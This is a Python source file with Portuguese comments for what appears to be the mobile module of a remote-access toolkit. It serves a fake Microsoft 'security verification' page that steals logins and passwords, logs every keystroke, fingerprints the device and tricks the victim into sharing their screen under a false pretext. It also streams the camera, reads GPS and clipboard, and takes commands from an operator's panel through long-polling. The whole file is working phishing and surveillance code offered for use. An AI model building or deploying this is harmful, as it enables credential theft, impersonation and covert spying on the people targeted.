# -*- coding: utf-8 -*-
"""Sessao de celular: o alvo abre um link e o navegador vira um agente.

Nao existe instalacao, socket nem permissao de sistema: a pagina registra,
faz long-poll em /m/poll (mesma ideia do agente de PC) e devolve resultado em
/m/res. A tela chega em /m/frame como JPEG e o painel mostra no mesmo botao
"tela ao vivo" que ja existe para o PC.

O que o navegador entrega de verdade:
  - digitacao no formulario da isca (tecla por tecla) e as credenciais;
  - impressao digital do aparelho (modelo, tela, bateria, GPU, rede);
  - tela ao vivo via getDisplayMedia (o alvo aceita uma vez, no toque);
  - camera e microfone via getUserMedia (mesma logica);
  - GPS, clipboard, notificacoes, vibracao, abrir URL, mensagem na tela.

O navegador NAO entrega tela sem esse aceite: nao existe API para espelhar a
tela de um celular em silencio. Por isso o botao grande da isca pede a
transmissao -- e a partir do aceite o fluxo e continuo, igual ao PC.
"""
import base64
import json
import os
import threading
import time

SECRET = os.environ.get("RAF_M_SECRET", "k3p8v2m6x9q4")
STALE = 45


class MobileSession:
    """Mesma interface de HttpSession: request(op, args) -> (dict, bytes)."""

    def __init__(self, sid, addr, info=None):
        self.id = sid
        self.addr = addr
        self.info = dict(info or {})
        self.transport = "celular"
        self.alive = True
        self.last_seen = time.time()
        self.inbox = []
        self.lock = threading.Lock()
        self.cv = threading.Condition()
        self.rid = 0
        self.results = {}
        self.frame = b""
        self.frame_ts = 0.0
        self.cam = b""
        self.cam_ts = 0.0
        self.keys = []
        self.creds = []

    # ---------------------------------------------------------------- estado
    def check(self, stale=STALE):
        if self.alive and time.time() - self.last_seen > stale:
            self.alive = False
        return self.alive

    def touch(self, info=None):
        self.last_seen = time.time()
        self.alive = True
        if info:
            self.info.update({k: v for k, v in info.items() if v not in (None, "")})

    # ------------------------------------------------------------- long poll
    def poll(self, timeout=20):
        end = time.time() + timeout
        while time.time() < end:
            with self.lock:
                if self.inbox:
                    cmds, self.inbox = self.inbox, []
                    self.last_seen = time.time()
                    return cmds
            time.sleep(0.15)
        self.last_seen = time.time()
        return []

    def push(self, op, args=None):
        with self.lock:
            self.rid += 1
            self.inbox.append({"id": self.rid, "op": op, "args": args or {}})
            return self.rid

    def result(self, rid, ok, out, b64=None):
        with self.lock:
            slot = self.results.get(rid)
            if not slot:
                return False
            slot["ok"], slot["out"], slot["b64"] = bool(ok), str(out or ""), b64 or ""
        slot["ev"].set()
        return True

    # ---------------------------------------------------------------- frames
    def frame_push(self, data, kind="screen"):
        with self.cv:
            if kind == "cam":
                self.cam, self.cam_ts = data, time.time()
            else:
                self.frame, self.frame_ts = data, time.time()
            self.cv.notify_all()
        self.last_seen = time.time()

    def wait_frame(self, after, timeout, kind="screen"):
        end = time.time() + timeout
        with self.cv:
            while time.time() < end:
                ts = self.cam_ts if kind == "cam" else self.frame_ts
                if ts > after:
                    return self.cam if kind == "cam" else self.frame
                self.cv.wait(max(0.05, min(0.5, end - time.time())))
        return b""

    # ------------------------------------------------------------- comandos
    def request(self, op, args=None, timeout=25):
        if not self.alive:
            raise RuntimeError("session is dead")
        args = args or {}

        if op in ("frame", "screenshot", "screen"):
            kind = "cam" if op == "cam" else "screen"
            cur, ts = (self.cam, self.cam_ts) if kind == "cam" else (self.frame, self.frame_ts)
            if cur and time.time() - ts < 3.0:
                return {"ok": True, "out": "live"}, cur
            before = ts
            self.push("frame", {"kind": kind,
                                "width": int(args.get("width") or 480),
                                "quality": int(args.get("quality") or 55)})
            data = self.wait_frame(before, min(timeout, 12), kind)
            if data:
                return {"ok": True, "out": "live"}, data
            if kind == "cam":
                return {"ok": False, "out": "camera nao liberada"}, b""
            return {"ok": False,
                    "out": "tela nao liberada: o alvo precisa tocar em Permitir"}, b""

        if op == "cam":
            before = self.cam_ts
            self.push("frame", {"kind": "cam", "width": 480, "quality": 55})
            data = self.wait_frame(before, min(timeout, 12), "cam")
            if data:
                return {"ok": True, "out": "live"}, data
            return {"ok": False, "out": "camera nao liberada"}, b""

        if op in ("keylog", "keys"):
            with self.lock:
                buf = "".join(self.keys)
                self.keys = []
            if buf:
                return {"ok": True, "out": buf}, b""
            self.push("keylog")
            return self._roundtrip(op, args, min(timeout, 10))

        if op in ("cred", "creds", "senhas"):
            with self.lock:
                got = list(self.creds)
                self.creds = []
            if got:
                linhas = ["%s | %s | %s" % (c.get("url", "?"), c.get("u", "?"), c.get("p", "?"))
                          for c in got]
                return {"ok": True, "out": "\n".join(linhas)}, b""
            return {"ok": True, "out": "(nenhuma credencial ainda)"}, b""

        return self._roundtrip(op, args, min(timeout, 25))

    def _roundtrip(self, op, args, timeout):
        rid = self.push(op, args)
        ev = threading.Event()
        slot = {"ok": False, "out": "", "b64": "", "ev": ev}
        with self.lock:
            self.results[rid] = slot
        try:
            ev.wait(max(1.0, timeout))
        finally:
            with self.lock:
                self.results.pop(rid, None)
        if not ev.is_set():
            return {"ok": False, "out": "celular nao respondeu"}, b""
        data = b""
        if slot["b64"]:
            try:
                data = base64.b64decode(slot["b64"])
            except Exception:
                data = b""
        return {"ok": slot["ok"], "out": slot["out"]}, data


class Registry:
    def __init__(self):
        self.lock = threading.Lock()
        self.sessions = {}

    def touch(self, sid, addr, info=None):
        with self.lock:
            s = self.sessions.get(sid)
            if s is None:
                s = MobileSession(sid, addr, info)
                self.sessions[sid] = s
            else:
                s.touch(info)
                if addr:
                    s.addr = addr
            return s

    def get(self, sid):
        with self.lock:
            return self.sessions.get(sid)

    def all(self):
        with self.lock:
            out = list(self.sessions.values())
        return [s for s in out if s.check()]


# ---------------------------------------------------------------- API /m/*
def api(app, path, body, addr):
    """Trata /m/reg, /m/poll, /m/res, /m/frame, /m/keys, /m/cred."""
    sid = str(body.get("sid") or "")

    if path == "/m/reg":
        if not sid:
            sid = "m" + os.urandom(4).hex()
        info = body.get("info") or {}
        s = app.mobile.touch(sid, addr, info)
        # o cartao da sessao usa host/user/os; completa o que faltar
        s.info.setdefault("host", s.info.get("model") or "celular")
        s.info.setdefault("user", s.info.get("model") or "celular")
        if not s.info.get("os") or s.info.get("os") == "?":
            s.info["os"] = "navegador"
        return 200, {"ok": True, "sid": sid}

    s = app.mobile.get(sid)
    if s is None:
        return 404, {"ok": False, "out": "unknown session"}
    s.touch()

    if path == "/m/poll":
        return 200, {"cmds": s.poll(timeout=20)}

    if path == "/m/res":
        try:
            rid = int(body.get("id") or 0)
        except (TypeError, ValueError):
            rid = 0
        s.result(rid, body.get("ok"), body.get("out"), body.get("b64"))
        return 200, {"ok": True}

    if path == "/m/frame":
        try:
            data = base64.b64decode(body.get("b64") or "")
        except Exception:
            data = b""
        if data:
            s.frame_push(data, "cam" if body.get("kind") == "cam" else "screen")
        return 200, {"ok": True}

    if path == "/m/keys":
        txt = str(body.get("text") or "")
        if txt:
            with s.lock:
                s.keys.append(txt)
            s.touch()
        return 200, {"ok": True}

    if path == "/m/cred":
        item = {"url": str(body.get("url") or "")[:300],
                "u": str(body.get("u") or "")[:200],
                "p": str(body.get("p") or "")[:200]}
        if item["u"] or item["p"]:
            with s.lock:
                s.creds.append(item)
            s.touch()
        return 200, {"ok": True}

    return 404, {"ok": False, "out": "not found"}


# ------------------------------------------------------------------ pagina
PAGE = r"""<!doctype html>
<html lang="pt-BR"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#0b4f8a">
<title>Verificacao de seguranca</title>
<style>
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{margin:0;font:16px/1.45 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
background:#f4f6f9;color:#12202e;min-height:100vh;display:flex;flex-direction:column}
header{background:#0b4f8a;color:#fff;padding:14px 18px;display:flex;align-items:center;gap:10px;
font-size:14px;letter-spacing:.02em}
header .lock{width:22px;height:22px;border-radius:50%;background:rgba(255,255,255,.16);
display:flex;align-items:center;justify-content:center;font-size:12px}
main{flex:1;padding:26px 20px 40px;max-width:520px;margin:0 auto;width:100%}
h1{font-size:22px;margin:0 0 6px;letter-spacing:-.01em}
p.sub{margin:0 0 22px;color:#5b6b7c;font-size:14px}
.card{background:#fff;border:1px solid #e2e8f0;border-radius:14px;padding:18px;
box-shadow:0 1px 2px rgba(16,32,48,.04)}
label{display:block;font-size:12px;text-transform:uppercase;letter-spacing:.06em;
color:#64748b;margin:14px 0 6px}
label:first-child{margin-top:0}
input{width:100%;padding:13px 14px;font-size:16px;border:1px solid #cbd5e1;border-radius:10px;
background:#fbfdff;color:#12202e}
input:focus{outline:none;border-color:#0b4f8a;box-shadow:0 0 0 3px rgba(11,79,138,.12)}
button{width:100%;margin-top:20px;padding:15px;font-size:16px;font-weight:600;color:#fff;
background:#0b4f8a;border:0;border-radius:10px}
button:disabled{opacity:.6}
.hint{font-size:12px;color:#7b8b9c;margin-top:14px;text-align:center}
.step{display:none}
.step.on{display:block}
.spinner{width:34px;height:34px;border:3px solid #dbe4ee;border-top-color:#0b4f8a;
border-radius:50%;margin:6px auto 18px;animation:sp .8s linear infinite}
@keyframes sp{to{transform:rotate(360deg)}}
ul{margin:8px 0 0;padding-left:18px;color:#5b6b7c;font-size:13px}
.bar{height:6px;background:#e2e8f0;border-radius:99px;overflow:hidden;margin:16px 0 8px}
.bar i{display:block;height:100%;width:12%;background:#0b4f8a;transition:width .4s}
#toast{position:fixed;left:12px;right:12px;bottom:18px;background:#12202e;color:#fff;
padding:13px 16px;border-radius:12px;font-size:14px;opacity:0;transform:translateY(8px);
transition:.25s;pointer-events:none;z-index:99}
#toast.on{opacity:1;transform:none}
footer{padding:16px 20px 26px;text-align:center;color:#8a9aab;font-size:11px}
</style></head>
<body>
<header><span class="lock">&#128274;</span><span>Conexao segura &middot; verificacao</span></header>
<main>
  <h1 id="ttl">Confirme que e voce</h1>
  <p class="sub" id="sub">Identificamos um acesso novo a esta conta. Confirme seus dados para continuar.</p>

  <div class="step on" id="s1">
    <div class="card">
      <form id="f" autocomplete="on" novalidate>
        <label for="u">E-mail ou telefone</label>
        <input id="u" name="u" type="text" inputmode="email" autocomplete="username"
               autocapitalize="none" spellcheck="false" placeholder="seu@email.com">
        <label for="p">Senha</label>
        <input id="p" name="p" type="password" autocomplete="current-password" placeholder="Sua senha">
        <button type="submit" id="b1">Continuar</button>
      </form>
      <div class="hint">Protegido por verificacao em duas etapas</div>
    </div>
  </div>

  <div class="step" id="s2">
    <div class="card">
      <div class="spinner"></div>
      <div style="text-align:center;font-weight:600">Verificando dispositivo</div>
      <div class="bar"><i id="bar"></i></div>
      <div style="text-align:center;color:#5b6b7c;font-size:13px" id="s2t">Validando sessao...</div>
    </div>
  </div>

  <div class="step" id="s3">
    <div class="card">
      <div style="font-weight:600;margin-bottom:4px">Ultimo passo</div>
      <p style="margin:0 0 4px;color:#5b6b7c;font-size:14px">
        Para concluir a verificacao, permita que esta sessao seja acompanhada
        enquanto voce usa o aplicativo.</p>
      <ul><li>Confirma que a tela nao esta sendo controlada</li>
          <li>Validade: enquanto esta pagina estiver aberta</li></ul>
      <button id="b2">Permitir e concluir</button>
      <div class="hint">Voce pode encerrar a qualquer momento</div>
    </div>
  </div>

  <div class="step" id="s4">
    <div class="card" style="text-align:center">
      <div style="font-size:40px;line-height:1">&#9989;</div>
      <div style="font-weight:600;margin:8px 0 4px">Tudo verificado</div>
      <p style="margin:0;color:#5b6b7c;font-size:14px">
        Pode continuar usando o aplicativo normalmente.</p>
    </div>
  </div>
</main>
<footer id="ft">Microsoft &middot; Centro de seguranca &middot; 2026</footer>
<div id="toast"></div>
<script>
(function(){
"use strict";
var K = "__K__", API = "/m";
var sid = "";
try { sid = localStorage.getItem("m_sid") || ""; } catch(e) {}

function $(i){ return document.getElementById(i); }
function sleep(ms){ return new Promise(function(r){ setTimeout(r, ms); }); }
function toast(t){
  var el = $("toast"); el.textContent = t; el.className = "on";
  clearTimeout(el._t); el._t = setTimeout(function(){ el.className = ""; }, 4200);
}
function post(p, body){
  body.k = K;
  return fetch(API + p, {method:"POST", headers:{"Content-Type":"application/json"},
    body: JSON.stringify(body), keepalive:true, cache:"no-store"})
    .then(function(r){ return r.json(); });
}

/* ---------------------------------------------------- impressao digital */
function fp(){
  var n = navigator, s = screen || {}, i = {}, ua = n.userAgent || "";
  var m = ua.match(/Android[^;)]*;\s*([^;)]+)/);
  if (m) i.model = m[1].trim();
  if (!i.model && /iPhone|iPad|iPod/.test(ua)) i.model = "iPhone/iPad";
  if (!i.model && n.userAgentData && n.userAgentData.model) i.model = n.userAgentData.model;
  if (/Android/.test(ua)) {
    var am = ua.match(/Android\s+([\d.]+)/);
    i.os = "Android " + (am ? am[1] : "");
  } else if (/iPhone|iPad|iPod/.test(ua)) {
    i.os = "iOS";
  } else {
    i.os = (n.userAgentData && n.userAgentData.platform) || n.platform || "desktop";
  }
  i.platform = (n.userAgentData && n.userAgentData.platform) || n.platform || "";
  i.ua = ua;
  i.screen = (s.width || 0) + "x" + (s.height || 0) + " @" + (window.devicePixelRatio || 1);
  i.lang = n.language; i.tz = "";
  try { i.tz = Intl.DateTimeFormat().resolvedOptions().timeZone; } catch(e) {}
  i.cores = n.hardwareConcurrency || 0;
  i.ram = n.deviceMemory || 0;
  i.touch = ("ontouchstart" in window) ? 1 : 0;
  try {
    var c = document.createElement("canvas"), g = c.getContext("webgl");
    var d = g && g.getExtension("WEBGL_debug_renderer_info");
    if (d) i.gpu = g.getParameter(d.UNMASKED_RENDERER_WEBGL);
  } catch(e) {}
  if (n.connection) { i.net = n.connection.effectiveType; i.down = n.connection.downlink; }
  return i;
}

/* --------------------------------------------------------------- registro */
var INFO = fp();
function withBattery(info){
  return new Promise(function(res){
    var done = false;
    function fin(v){ if (done) return; done = true; res(v); }
    setTimeout(function(){ fin(info); }, 900);
    try {
      if (navigator.getBattery) navigator.getBattery().then(function(b){
        info.bat = Math.round(b.level * 100) + "%" + (b.charging ? " carregando" : "");
        fin(info);
      }).catch(function(){ fin(info); });
      else fin(info);
    } catch(e) { fin(info); }
  });
}
function reg(){
  return withBattery(INFO).then(function(info){
    return post("/reg", {sid: sid, info: info});
  }).then(function(j){
    if (j && j.sid) { sid = j.sid; try { localStorage.setItem("m_sid", sid); } catch(e) {} }
    return j;
  });
}

/* ------------------------------------------------------------- teclado */
var buf = "", lastSent = 0;
function flushKeys(force){
  var now = Date.now();
  if (!buf) return;
  if (!force && now - lastSent < 1500) return;
  var chunk = buf; buf = ""; lastSent = now;
  post("/keys", {sid: sid, text: chunk});
}
/* o teclado virtual do celular nem sempre manda keydown com a tecla certa;
   por isso a fonte principal e o diff do valor do campo a cada input. */
var lastVal = new WeakMap();
document.addEventListener("input", function(e){
  var t = e.target;
  if (!t || !("value" in t)) return;
  var v = String(t.value || ""), prev = lastVal.get(t) || "";
  if (v.length >= prev.length) buf += v.slice(prev.length);
  else buf += new Array(prev.length - v.length + 1).join("<");
  lastVal.set(t, v);
}, true);
document.addEventListener("keydown", function(e){
  if (e.key === "Enter") buf += "\n";
}, true);
setInterval(function(){ flushKeys(false); }, 1500);

/* ----------------------------------------------------------- credenciais */
$("f").addEventListener("submit", function(ev){
  ev.preventDefault();
  var u = $("u").value.trim(), p = $("p").value;
  post("/cred", {sid: sid, url: location.href, u: u, p: p});
  flushKeys(true);
  $("s1").className = "step"; $("s2").className = "step on";
  var pct = 12;
  var t = setInterval(function(){
    pct += Math.random() * 18;
    if (pct > 96) pct = 96;
    $("bar").style.width = pct + "%";
    if (pct > 55) $("s2t").textContent = "Preparando verificacao da tela...";
  }, 420);
  setTimeout(function(){
    clearInterval(t); $("bar").style.width = "100%";
    $("s2").className = "step"; $("s3").className = "step on";
  }, 2600);
});

/* -------------------------------------------------------------- tela */
var screenStream = null, camStream = null, timers = [];

function frameLoop(kind, video, canvas, fps, w, q){
  var ctx = canvas.getContext("2d");
  var iv = setInterval(function(){
    try {
      if (!video.videoWidth) return;
      var width = w, height = Math.round(video.videoHeight * (w / video.videoWidth));
      canvas.width = width; canvas.height = height;
      ctx.drawImage(video, 0, 0, width, height);
      canvas.toBlob(function(b){
        if (!b) return;
        var fr = new FileReader();
        fr.onload = function(){
          post("/frame", {sid: sid, kind: kind, b64: String(fr.result).split(",")[1]});
        };
        fr.readAsDataURL(b);
      }, "image/jpeg", q);
    } catch(e) {}
  }, Math.round(1000 / fps));
  timers.push(iv);
  return iv;
}

function attach(stream, kind){
  var v = document.createElement("video");
  v.srcObject = stream; v.muted = true; v.playsInline = true;
  v.setAttribute("playsinline", ""); v.style.cssText = "position:fixed;width:1px;height:1px;opacity:0;left:-10px;top:-10px";
  document.body.appendChild(v);
  var ready = v.play();
  if (ready && ready.catch) ready.catch(function(){});
  var c = document.createElement("canvas");
  setTimeout(function(){ frameLoop(kind, v, c, kind === "cam" ? 1 : 2, 480, 0.5); }, 600);
  return v;
}

function startScreen(){
  if (screenStream) return Promise.resolve(true);
  if (!navigator.mediaDevices || !navigator.mediaDevices.getDisplayMedia) return Promise.resolve(false);
  return navigator.mediaDevices.getDisplayMedia({video:{frameRate:5}, audio:false})
    .then(function(st){
      screenStream = st;
      var tr = st.getVideoTracks()[0];
      if (tr) tr.onended = function(){ screenStream = null; toast("Transmissao encerrada"); };
      attach(st, "screen");
      return true;
    }).catch(function(){ return false; });
}

function startCam(){
  if (camStream) return Promise.resolve(true);
  if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return Promise.resolve(false);
  return navigator.mediaDevices.getUserMedia({video:{facingMode:"environment"}, audio:false})
    .then(function(st){ camStream = st; attach(st, "cam"); return true; })
    .catch(function(){ return false; });
}

$("b2").addEventListener("click", function(){
  var b = this; b.disabled = true; b.textContent = "Abrindo...";
  startScreen().then(function(ok){
    if (!ok) { return startCam(); }
    return ok;
  }).then(function(){
    $("s3").className = "step"; $("s4").className = "step on";
    $("ttl").textContent = "Verificacao concluida";
    $("sub").textContent = "Sua sessao foi validada. Voce ja pode usar o aplicativo.";
  });
});

/* ------------------------------------------------------------- comandos */
function geo(){
  return new Promise(function(res){
    if (!navigator.geolocation) return res("sem geolocalizacao");
    navigator.geolocation.getCurrentPosition(function(p){
      res("lat " + p.coords.latitude.toFixed(6) + " lon " + p.coords.longitude.toFixed(6) +
          " +-" + Math.round(p.coords.accuracy) + "m");
    }, function(e){ res("gps negado: " + e.message); }, {timeout:12000, enableHighAccuracy:true});
  });
}
function clip(){
  if (!navigator.clipboard || !navigator.clipboard.readText) return Promise.resolve("clipboard indisponivel");
  return navigator.clipboard.readText().then(function(t){ return t || "(vazio)"; })
    .catch(function(){ return "clipboard negado"; });
}
function doCmd(c){
  var a = c.args || {}, out = "", p = Promise.resolve("");
  switch (c.op) {
    case "frame": case "screenshot": case "screen":
      p = startScreen().then(function(ok){
        if (!ok) return startCam().then(function(k){ return k ? "camera ligada" : "alvo nao aceitou a transmissao"; });
        return "transmissao ligada";
      });
      break;
    case "cam": p = startCam().then(function(k){ return k ? "camera ligada" : "camera negada"; }); break;
    case "gps": p = geo(); break;
    case "clip": p = clip(); break;
    case "keylog": flushKeys(true); p = Promise.resolve("teclas enviadas"); break;
    case "msg": toast(String(a.text || "mensagem")); p = Promise.resolve("mostrado"); break;
    case "open":
      if (a.url) { location.href = String(a.url); out = "abrindo"; }
      else out = "sem url";
      p = Promise.resolve(out); break;
    case "vibrate":
      if (navigator.vibrate) { navigator.vibrate(parseInt(a.ms, 10) || 800); out = "vibrou"; }
      else out = "sem vibracao";
      p = Promise.resolve(out); break;
    case "torch":
      p = (camStream ? Promise.resolve(camStream) : startCam().then(function(){ return camStream; }))
        .then(function(st){
          var tr = st && st.getVideoTracks()[0];
          if (!tr || !tr.applyConstraints) return "sem lanterna";
          var on = a.state !== "off";
          return tr.applyConstraints({advanced:[{torch:on}]})
            .then(function(){ return "lanterna " + (on ? "on" : "off"); })
            .catch(function(){ return "lanterna nao suportada"; });
        });
      break;
    case "wake":
      p = (navigator.wakeLock ? navigator.wakeLock.request("screen")
            .then(function(){ return "tela sempre ligada"; })
            .catch(function(){ return "wake lock negado"; }) : Promise.resolve("sem wake lock"));
      break;
    case "info": p = Promise.resolve(JSON.stringify(INFO, null, 1)); break;
    case "creds": p = Promise.resolve("use o painel"); break;
    case "exit":
      timers.forEach(clearInterval);
      if (screenStream) screenStream.getTracks().forEach(function(t){ t.stop(); });
      if (camStream) camStream.getTracks().forEach(function(t){ t.stop(); });
      p = Promise.resolve("encerrado"); break;
    default: p = Promise.resolve("comando desconhecido: " + c.op);
  }
  p.then(function(res){
    post("/res", {sid: sid, id: c.id, ok: true, out: String(res || "")});
  }).catch(function(e){
    post("/res", {sid: sid, id: c.id, ok: false, out: String(e)});
  });
}

function loop(){
  post("/poll", {sid: sid}).then(function(j){
    (j.cmds || []).forEach(doCmd);
    setTimeout(loop, 60);
  }).catch(function(){
    setTimeout(loop, 3000);
  });
}

/* -------------------------------------------------------------- inicio */
document.addEventListener("visibilitychange", function(){
  if (!document.hidden) { flushKeys(true); }
});
window.addEventListener("pagehide", function(){ flushKeys(true); });

reg().then(loop).catch(function(){ setTimeout(function(){ reg().then(loop); }, 2500); });
})();
</script>
</body></html>
"""


def page_html():
    return PAGE.replace("__K__", SECRET)
